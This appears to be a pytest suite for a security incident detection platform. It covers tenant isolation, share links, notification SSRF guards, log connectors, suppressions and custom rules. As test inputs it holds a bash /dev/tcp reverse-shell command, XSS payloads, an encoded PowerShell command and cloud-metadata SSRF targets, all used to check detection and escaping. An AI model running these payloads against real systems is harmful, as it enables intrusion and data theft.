from __future__ import annotations

import asyncio
from datetime import datetime, timedelta, timezone
from unittest.mock import patch

import pytest
from sqlalchemy import select

from app.db import SessionLocal
from app.models import ShareLink, Suppression, utcnow
from app.notify import DeliveryResult, UnsafeTargetError, build_webhook_payload, ensure_safe_resolution, validate_target_shape
from app.share_page import markdown_to_html

CUSTOM_RULE_YAML = """
- id: CUS-001
  title: Custom whoami detection
  description: Detects interactive whoami execution.
  severity: Medium
  confidence: 0.7
  tactic: Discovery
  technique: T1033
  technique_name: System Owner/User Discovery
  kind: match
  where:
    event_type: command_execution
    command_regex: '(?i)^whoami$'
  group_by: [source_ip]
"""


# --------------------------------------------------------------------------- website / console
def test_website_and_console_are_served(client):
    home = client.get("/")
    assert home.status_code == 200
    assert "Kavach" in home.text and "Start free pilot" in home.text
    assert "Content-Security-Policy" in home.headers
    assert client.get("/styles.css").status_code == 200
    assert client.get("/site.js").status_code == 200

    console = client.get("/app/")
    assert console.status_code == 200
    assert "Console" in console.text
    assert client.get("/app/app.js").status_code == 200
    assert client.get("/app/styles.css").status_code == 200


# --------------------------------------------------------------------------- leads
def test_leads_capture_and_admin_only_listing(client, signup):
    res = client.post("/api/v1/leads", json={
        "name": "Priya Sharma", "email": "priya@mssp.example", "company": "SecureOps MSSP",
        "role": "SOC Manager", "message": "We triage 400 alerts/day for 30 SMB clients.",
    })
    assert res.status_code == 201
    assert res.json()["ok"] is True

    assert client.get("/api/v1/leads").status_code == 401

    admin = signup(org_name="Kavach Platform", email="admin@kavach.test")
    leads = client.get("/api/v1/leads", headers=admin["headers"])
    assert leads.status_code == 200
    items = leads.json()["items"]
    assert len(items) == 1 and items[0]["email"] == "priya@mssp.example" and items[0]["company"] == "SecureOps MSSP"

    # A normal customer owner must NOT see platform leads.
    other = signup(org_name="Some MSSP")
    assert client.get("/api/v1/leads", headers=other["headers"]).status_code == 403

    bad = client.post("/api/v1/leads", json={"name": "X", "email": "not-an-email"})
    assert bad.status_code == 422


# --------------------------------------------------------------------------- clients
def _make_viewer(client, owner):
    created = client.post("/api/v1/team", json={"name": "Viewer", "email": "viewer@acme.test", "role": "viewer"}, headers=owner["headers"])
    assert created.status_code == 201
    login = client.post("/api/v1/auth/login", json={"email": "viewer@acme.test", "password": created.json()["temporary_password"]})
    return {"Authorization": f"Bearer {login.json()['token']}"}


def test_client_subaccounts_scope_and_brand_incidents(client, signup, sample_files):
    owner = signup()
    h = owner["headers"]

    created = client.post("/api/v1/clients", json={"name": "Acme Finance", "contact_email": "soc@acmefinance.test"}, headers=h)
    assert created.status_code == 201
    client_a = created.json()
    client_b = client.post("/api/v1/clients", json={"name": "Beta Health"}, headers=h).json()

    res = client.post(f"/api/v1/demo/sample?client_id={client_a['id']}", headers=h)
    assert res.status_code == 200
    incident = res.json()["incidents"][0]
    assert incident["client_id"] == client_a["id"]
    assert incident["client_name"] == "Acme Finance"

    detail = client.get(f"/api/v1/incidents/{incident['id']}", headers=h).json()
    assert "**Client:** Acme Finance" in detail["report_markdown"]
    assert detail["client_name"] == "Acme Finance"

    # Filtering by client
    assert client.get(f"/api/v1/incidents?client_id={client_a['id']}", headers=h).json()["total"] == 1
    assert client.get(f"/api/v1/incidents?client_id={client_b['id']}", headers=h).json()["total"] == 0
    assert client.get("/api/v1/incidents", headers=h).json()["total"] == 1

    clients = client.get("/api/v1/clients", headers=h).json()["items"]
    by_name = {c["name"]: c for c in clients}
    assert by_name["Acme Finance"]["incident_count"] == 1

    # Organisations are isolated: Org B cannot see or use Org A's client.
    other = signup(org_name="Other MSSP")
    assert client.get("/api/v1/clients", headers=other["headers"]).json()["items"] == []
    assert client.post("/api/v1/demo/sample?client_id=" + client_a["id"], headers=other["headers"]).status_code == 404
    assert client.patch(f"/api/v1/clients/{client_a['id']}", json={"name": "Hijacked"}, headers=other["headers"]).status_code == 404

    # Archiving blocks new logs for the client
    archived = client.patch(f"/api/v1/clients/{client_a['id']}", json={"is_active": False}, headers=h)
    assert archived.status_code == 200 and archived.json()["is_active"] is False
    blocked = client.post(f"/api/v1/demo/sample?client_id={client_a['id']}", headers=h)
    assert blocked.status_code == 422

    # Viewers cannot create clients
    viewer_headers = _make_viewer(client, owner)
    assert client.post("/api/v1/clients", json={"name": "Nope"}, headers=viewer_headers).status_code == 403
    assert client.get("/api/v1/clients", headers=viewer_headers).status_code == 200


# --------------------------------------------------------------------------- PDF + share links
def test_pdf_export(client, signup):
    owner = signup()
    h = owner["headers"]
    client_id = client.post("/api/v1/clients", json={"name": "Acme Finance"}, headers=h).json()["id"]
    res = client.post(f"/api/v1/demo/sample?client_id={client_id}", headers=h)
    incident_id = res.json()["incidents"][0]["id"]

    assert client.get(f"/api/v1/incidents/{incident_id}/report.pdf").status_code == 401
    other = signup(org_name="Other MSSP")
    assert client.get(f"/api/v1/incidents/{incident_id}/report.pdf", headers=other["headers"]).status_code == 404

    pdf = client.get(f"/api/v1/incidents/{incident_id}/report.pdf", headers=h)
    assert pdf.status_code == 200
    assert pdf.headers["content-type"] == "application/pdf"
    assert "kavach-incident-" in pdf.headers["content-disposition"]
    assert pdf.content[:5] == b"%PDF-"
    assert len(pdf.content) > 3000


def test_share_links_lifecycle_and_xss_safety(client, signup):
    owner = signup()
    h = owner["headers"]
    client_id = client.post("/api/v1/clients", json={"name": "Acme Finance"}, headers=h).json()["id"]

    # Create an incident whose evidence contains HTML injection payload.
    logs = [{
        "timestamp": "2026-07-12T15:05:00Z", "ip": "198.51.100.5", "user": "deploy", "host": "web-01",
        "event": "command_execution",
        "command": 'bash -i >& /dev/tcp/198.51.100.5/4444 0>&1 ; echo "<script>alert(1)</script>"',
    }]
    res = client.post("/api/v1/ingest/json", json={"logs": logs, "client_id": client_id}, headers=h)
    assert res.status_code == 200
    incident_id = res.json()["incidents"][0]["id"]
    assert res.json()["incidents"][0]["client_id"] == client_id

    created = client.post(f"/api/v1/incidents/{incident_id}/share", json={"expires_in_days": 7}, headers=h)
    assert created.status_code == 201
    share = created.json()
    assert share["url"].startswith("/share/")
    share_id = share["id"]

    # Public view (no auth)
    page = client.get(share["url"])
    assert page.status_code == 200
    assert "Acme Finance" in page.text and owner["org"]["name"] in page.text
    assert "Download PDF" in page.text
    assert "default-src 'none'" in page.headers["Content-Security-Policy"]
    assert page.headers["X-Robots-Tag"] == "noindex, nofollow"
    # The injected HTML must be escaped, never executed.
    assert "<script>alert(1)</script>" not in page.text
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in page.text

    pdf = client.get(share["url"] + "/pdf")
    assert pdf.status_code == 200 and pdf.content[:5] == b"%PDF-"

    shares = client.get(f"/api/v1/incidents/{incident_id}/shares", headers=h).json()["items"]
    assert shares[0]["view_count"] == 1

    # Another org cannot revoke it; owner can.
    other = signup(org_name="Other MSSP")
    assert client.delete(f"/api/v1/shares/{share_id}", headers=other["headers"]).status_code == 404
    assert client.delete(f"/api/v1/shares/{share_id}", headers=h).status_code == 200
    assert client.get(share["url"]).status_code == 404
    assert client.get(share["url"] + "/pdf").status_code == 404
    assert "Link unavailable" in client.get(share["url"]).text

    # Expired links are rejected.
    second = client.post(f"/api/v1/incidents/{incident_id}/share", json={"expires_in_days": 1}, headers=h).json()
    with SessionLocal() as db:
        link = db.scalar(select(ShareLink).where(ShareLink.id == second["id"]))
        link.expires_at = datetime.now(timezone.utc) - timedelta(minutes=5)
        db.commit()
    assert client.get(second["url"]).status_code == 404

    # Invalid token / path traversal attempts
    assert client.get("/share/not-a-real-token").status_code == 404
    assert client.post(f"/api/v1/incidents/{incident_id}/share", json={"expires_in_days": 999}, headers=h).status_code == 422

    # Viewer cannot create links
    viewer_headers = _make_viewer(client, owner)
    assert client.post(f"/api/v1/incidents/{incident_id}/share", json={"expires_in_days": 7}, headers=viewer_headers).status_code == 403


def test_markdown_to_html_escapes_html():
    html = markdown_to_html("# Title\n\nHello <script>alert(1)</script> **bold** [x](javascript:alert(1))\n\n| A | B |\n|---|---|\n| <img src=x onerror=alert(1)> | `code` |")
    assert "<script>alert(1)</script>" not in html
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html
    assert "<strong>bold</strong>" in html
    assert 'href="javascript:' not in html and 'href="alert' not in html
    assert "[x](javascript:alert(1))" in html
    assert "&lt;img src=x onerror=alert(1)&gt;" in html
    assert "<code>code</code>" in html


# --------------------------------------------------------------------------- notifications
def _fake_post_factory(calls):
    async def _fake_post(url, payload):
        calls.append((url, payload))
        return DeliveryResult(ok=True, status="http_200")
    return _fake_post


async def _noop_resolve(url):
    return None


def test_notifications_dispatch_test_endpoint_and_rules(client, signup):
    owner = signup()
    h = owner["headers"]
    calls: list = []

    with patch("app.notify.ensure_safe_resolution", new=_noop_resolve), patch("app.notify._post_json", new=_fake_post_factory(calls)):
        created = client.post("/api/v1/notifications", json={
            "name": "SOC Slack", "kind": "slack", "target": "https://hooks.slack.com/services/T000/B000/XXXX", "min_severity": "Critical",
        }, headers=h)
        assert created.status_code == 201
        channel = created.json()

        tested = client.post(f"/api/v1/notifications/{channel['id']}/test", headers=h)
        assert tested.status_code == 200 and tested.json()["ok"] is True
        assert len(calls) == 1 and "test notification" in calls[0][1]["text"].lower()

        # Critical incident -> dispatched
        res = client.post("/api/v1/demo/sample", headers=h)
        assert res.json()["stats"]["incidents_created"] == 1
        assert len(calls) == 2
        url, payload = calls[1]
        assert url == channel["target"]
        assert "Critical" in payload["text"] and "Review:" in payload["text"]

        # High-only incident must NOT dispatch to a Critical-only channel
        logs = [
            {"timestamp": f"2026-07-12T10:00:{i:02d}Z", "ip": "203.0.113.9", "event": "login_failed", "user": "root"}
            for i in range(6)
        ]
        high = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
        assert high.status_code == 200 and high.json()["incidents"][0]["severity"] == "High"
        assert len(calls) == 2

        listed = client.get("/api/v1/notifications", headers=h).json()["items"]
        assert listed[0]["last_status"] == "http_200" and listed[0]["last_notified_at"]

        assert client.delete(f"/api/v1/notifications/{channel['id']}", headers=h).status_code == 200
        assert client.get("/api/v1/notifications", headers=h).json()["items"] == []


def test_notification_target_validation_and_ssrf_guards(client, signup):
    owner = signup()
    h = owner["headers"]
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "slack", "target": "http://hooks.slack.com/x"}, headers=h).status_code == 422
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "slack", "target": "https://localhost/hook"}, headers=h).status_code == 422
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "webhook", "target": "https://127.0.0.1/hook"}, headers=h).status_code == 422
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "email", "target": "not-an-email"}, headers=h).status_code == 422
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "slack", "target": "https://hooks.slack.com/x", "min_severity": "Bogus"}, headers=h).status_code == 422

    with pytest.raises(ValueError):
        validate_target_shape("webhook", "https://169.254.169.254/latest/meta-data")
    with pytest.raises(UnsafeTargetError):
        asyncio.run(ensure_safe_resolution("https://127.0.0.1/hook"))
    with pytest.raises(UnsafeTargetError):
        asyncio.run(ensure_safe_resolution("https://localhost/hook"))

    # Teams payload shape
    from app.models import Incident, NotificationChannel, Organization
    org = Organization(id="o1", name="Org", slug="org")
    inc = Incident(id="i1", org_id="o1", title="T", threat_type="T", severity="Critical", status="pending_approval",
                   risk_score=100, confidence=0.9, source_ips=[], mitre=[], event_count=3)
    channel = NotificationChannel(id="c1", org_id="o1", name="Teams", kind="teams", target="https://example.com/hook")
    payload = build_webhook_payload(channel, org, inc)
    assert payload["@type"] == "MessageCard" and payload["sections"][0]["facts"][0]["value"] == "Critical"


def test_viewer_cannot_manage_notifications(client, signup):
    owner = signup()
    viewer_headers = _make_viewer(client, owner)
    assert client.post("/api/v1/notifications", json={"name": "x", "kind": "slack", "target": "https://hooks.slack.com/x"}, headers=viewer_headers).status_code == 403
    assert client.get("/api/v1/notifications", headers=viewer_headers).status_code == 200


# --------------------------------------------------------------------------- connectors
def test_syslog_connector_mixed_lines(client, signup):
    owner = signup()
    h = {**owner["headers"], "Content-Type": "text/plain"}
    ssh_lines = "\n".join(
        f"Jul 12 10:00:{i:02d} web-01 sshd[{i}]: Failed password for root from 198.51.100.91 port 4000{i} ssh2" for i in range(6)
    )
    web_lines = "\n".join(
        f'198.51.100.91 - - [12/Jul/2026:10:00:{i:02d} +0000] "GET /.env HTTP/1.1" 404 100 "-" "curl/8.0"' for i in range(3)
    )
    res = client.post("/api/v1/ingest/syslog", content=ssh_lines + "\n" + web_lines, headers=h)
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["events_parsed"] == 9
    assert data["stats"]["incidents_created"] == 1
    incident = data["incidents"][0]
    assert incident["severity"] == "High"
    techniques = {m["technique"] for m in incident["mitre"]}
    assert {"T1110.001", "T1552.001"} <= techniques

    assert client.post("/api/v1/ingest/syslog", content="hello world\nnot a log", headers=h).status_code == 422


def test_wazuh_connector(client, signup):
    owner = signup()
    alerts = [
        {
            "timestamp": f"2026-07-12T10:00:{i:02d}.000+0000",
            "agent": {"name": "web-01"},
            "rule": {"id": "5712", "level": 10, "description": "Multiple authentication failures"},
            "data": {"srcip": "198.51.100.88", "srcuser": "root"},
            "full_log": "",
        }
        for i in range(5)
    ]
    res = client.post("/api/v1/ingest/wazuh", json={"alerts": alerts}, headers=owner["headers"])
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["incidents_created"] == 1
    incident = data["incidents"][0]
    assert incident["severity"] == "High"
    detail = client.get(f"/api/v1/incidents/{incident['id']}", headers=owner["headers"]).json()
    assert detail["events"] and all(ev["source"] == "wazuh" for ev in detail["events"])
    assert detail["events"][0]["meta"].get("wazuh_rule_id") == "5712"

    assert client.post("/api/v1/ingest/wazuh", json={"alerts": []}, headers=owner["headers"]).status_code == 422


def test_elastic_connector_with_windows_ecs_fields(client, signup):
    owner = signup()
    hits = [
        {
            "_source": {
                "@timestamp": f"2026-07-12T10:00:{i:02d}Z",
                "source": {"ip": "198.51.100.77"},
                "user": {"name": "administrator"},
                "host": {"name": "WIN-DC01"},
                "event": {"code": "4625", "action": "login_failed", "category": ["authentication"]},
            }
        }
        for i in range(6)
    ]
    res = client.post("/api/v1/ingest/elastic", json={"hits": {"hits": hits}}, headers=owner["headers"])
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["incidents_created"] == 1
    incident = data["incidents"][0]
    assert incident["severity"] == "High"
    assert "T1110.001" in {m["technique"] for m in incident["mitre"]}
    detail = client.get(f"/api/v1/incidents/{incident['id']}", headers=owner["headers"]).json()
    assert detail["events"][0]["source"] == "elastic"
    assert detail["events"][0]["meta"].get("windows_event_id") == 4625


def test_windows_event_log_sequence_and_powershell(client, signup):
    owner = signup()
    h = owner["headers"]
    events = [
        {"EventID": 4625, "TimeCreated": f"2026-07-12T10:00:{i:02d}Z", "IpAddress": "198.51.100.70",
         "TargetUserName": "administrator", "Computer": "WIN-DC01"}
        for i in range(6)
    ]
    events.append({"EventID": 4624, "TimeCreated": "2026-07-12T10:01:30Z", "IpAddress": "198.51.100.70",
                   "TargetUserName": "administrator", "Computer": "WIN-DC01"})
    res = client.post("/api/v1/ingest/json", json={"logs": events}, headers=h)
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["incidents_created"] == 1
    assert data["incidents"][0]["severity"] == "Critical"
    assert {"T1110.001", "T1078"} <= {m["technique"] for m in data["incidents"][0]["mitre"]}

    ps = [{
        "EventID": 4688, "TimeCreated": "2026-07-12T10:05:00Z", "IpAddress": "198.51.100.71",
        "TargetUserName": "deploy", "Computer": "WIN-APP01",
        "CommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==",
    }]
    res2 = client.post("/api/v1/ingest/json", json={"logs": ps}, headers=h)
    assert res2.status_code == 200
    assert res2.json()["stats"]["incidents_created"] == 1
    assert res2.json()["incidents"][0]["severity"] == "High"
    assert "T1059.001" in {m["technique"] for m in res2.json()["incidents"][0]["mitre"]}


def test_cloudtrail_ingestion_and_rule(client, signup):
    owner = signup()
    records = [
        {"eventTime": "2026-07-12T10:10:00Z", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey",
         "sourceIPAddress": "198.51.100.72", "awsRegion": "ap-south-1", "recipientAccountId": "123456789012",
         "userIdentity": {"type": "IAMUser", "userName": "deploy", "arn": "arn:aws:iam::123456789012:user/deploy"}},
        {"eventTime": "2026-07-12T10:11:00Z", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging",
         "sourceIPAddress": "198.51.100.72", "awsRegion": "ap-south-1", "recipientAccountId": "123456789012",
         "userIdentity": {"type": "IAMUser", "userName": "deploy"}},
        {"eventTime": "2026-07-12T10:12:00Z", "eventSource": "s3.amazonaws.com", "eventName": "ListBuckets",
         "sourceIPAddress": "198.51.100.72", "awsRegion": "ap-south-1", "recipientAccountId": "123456789012",
         "userIdentity": {"type": "IAMUser", "userName": "deploy"}},
    ]
    res = client.post("/api/v1/ingest/json", json={"logs": records, "source_name": "cloudtrail-demo"}, headers=owner["headers"])
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["incidents_created"] == 1
    incident = data["incidents"][0]
    assert incident["severity"] == "High"
    assert "T1098" in {m["technique"] for m in incident["mitre"]}
    detail = client.get(f"/api/v1/incidents/{incident['id']}", headers=owner["headers"]).json()
    sources = {ev["source"] for ev in detail["events"]}
    assert sources == {"cloudtrail"}
    assert detail["events"][0]["username"] == "deploy"


# --------------------------------------------------------------------------- suppressions
def test_suppressions_filters_findings_and_respects_scope(client, signup):
    owner = signup()
    h = owner["headers"]
    logs = [
        {"timestamp": f"2026-07-12T10:00:{i:02d}Z", "ip": "203.0.113.9", "event": "login_failed", "user": "root"}
        for i in range(6)
    ]
    first = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert first.status_code == 200 and first.json()["stats"]["incidents_created"] == 1

    # Invalid suppressions
    assert client.post("/api/v1/suppressions", json={"name": "x", "field": "bogus", "value": "1"}, headers=h).status_code == 422
    assert client.post("/api/v1/suppressions", json={"name": "x", "field": "raw", "match_type": "regex", "value": "("}, headers=h).status_code == 422

    created = client.post("/api/v1/suppressions", json={
        "name": "Known scanner", "rule_id": "KVC-001", "field": "source_ip", "match_type": "exact", "value": "203.0.113.9",
        "note": "Authorised scanner",
    }, headers=h)
    assert created.status_code == 201
    suppression_id = created.json()["id"]

    second = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert second.status_code == 200 and second.json()["stats"]["incidents_created"] == 0

    # Same IP with a different rule still fires when the suppression is rule-scoped.
    other_rule = [{"timestamp": "2026-07-12T10:00:00Z", "ip": "203.0.113.9", "event": "command_execution", "command": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}]
    third = client.post("/api/v1/ingest/json", json={"logs": other_rule}, headers=h)
    assert third.status_code == 200 and third.json()["stats"]["incidents_created"] == 1
    assert third.json()["incidents"][0]["severity"] == "Critical"

    # Cross-tenant delete fails; viewer cannot create.
    other_org = signup(org_name="Other MSSP")
    assert client.delete(f"/api/v1/suppressions/{suppression_id}", headers=other_org["headers"]).status_code == 404
    viewer_headers = _make_viewer(client, owner)
    assert client.post("/api/v1/suppressions", json={"name": "x", "field": "source_ip", "value": "1.2.3.4"}, headers=viewer_headers).status_code == 403

    # Expired suppressions stop suppressing.
    with SessionLocal() as db:
        row = db.scalar(select(Suppression).where(Suppression.id == suppression_id))
        row.expires_at = datetime.now(timezone.utc) - timedelta(minutes=1)
        db.commit()
    fourth = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert fourth.status_code == 200 and fourth.json()["stats"]["incidents_created"] == 1

    actions = [row["action"] for row in client.get("/api/v1/audit-logs", headers=h).json()["items"]]
    assert "suppression.created" in actions


# --------------------------------------------------------------------------- custom rules
def test_custom_rules_lifecycle_and_validation(client, signup):
    owner = signup()
    h = owner["headers"]
    logs = [{"timestamp": "2026-07-12T10:00:00Z", "ip": "198.51.100.33", "event": "command_execution", "command": "whoami"}]

    baseline = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert baseline.status_code == 200 and baseline.json()["stats"]["incidents_created"] == 0

    created = client.post("/api/v1/custom-rules", json={"name": "Discovery pack", "yaml_text": CUSTOM_RULE_YAML}, headers=h)
    assert created.status_code == 201, created.text
    pack = created.json()
    assert pack["rules"][0]["id"] == "CUS-001" and pack["rules"][0]["severity"] == "Medium"

    # Duplicate ID within the same workspace is rejected
    dup = client.post("/api/v1/custom-rules", json={"name": "Dup", "yaml_text": CUSTOM_RULE_YAML}, headers=h)
    assert dup.status_code == 409

    res = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert res.status_code == 200, res.text
    data = res.json()
    assert data["stats"]["incidents_created"] == 1
    incident = data["incidents"][0]
    assert incident["severity"] == "Medium"
    assert incident["mitre"][0]["technique"] == "T1033"
    assert "CUS-001" in incident["title"] or incident["threat_type"] == "Custom whoami detection"

    # Other orgs do not get the custom rule
    other = signup(org_name="Other MSSP")
    other_res = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=other["headers"])
    assert other_res.status_code == 200 and other_res.json()["stats"]["incidents_created"] == 0

    # Invalid packs
    bad_prefix = CUSTOM_RULE_YAML.replace("CUS-001", "BAD-001")
    assert client.post("/api/v1/custom-rules", json={"name": "Bad", "yaml_text": bad_prefix}, headers=h).status_code == 422
    bad_regex = CUSTOM_RULE_YAML.replace("CUS-001", "CUS-002").replace("(?i)^whoami$", "(")
    assert client.post("/api/v1/custom-rules", json={"name": "Bad regex", "yaml_text": bad_regex}, headers=h).status_code == 422
    assert client.post("/api/v1/custom-rules", json={"name": "Empty", "yaml_text": "rules: []"}, headers=h).status_code == 422

    # Viewer cannot create; delete removes effect
    viewer_headers = _make_viewer(client, owner)
    assert client.post("/api/v1/custom-rules", json={"name": "x", "yaml_text": CUSTOM_RULE_YAML}, headers=viewer_headers).status_code == 403
    assert client.delete(f"/api/v1/custom-rules/{pack['id']}", headers=h).status_code == 200
    after = client.post("/api/v1/ingest/json", json={"logs": logs}, headers=h)
    assert after.status_code == 200 and after.json()["stats"]["incidents_created"] == 0


def test_eval_dataset_includes_new_sources():
    """Guard: the eval dataset must keep covering Windows, PowerShell and CloudTrail cases."""
    import json
    from pathlib import Path

    root = Path(__file__).resolve().parent.parent
    dataset = json.loads((root / "evals" / "dataset.json").read_text(encoding="utf-8"))
    ids = {case["id"] for case in dataset["cases"]}
    assert {"windows-bruteforce", "windows-powershell-encoded", "cloudtrail-access-key-creation"} <= ids
    assert len(dataset["cases"]) >= 16
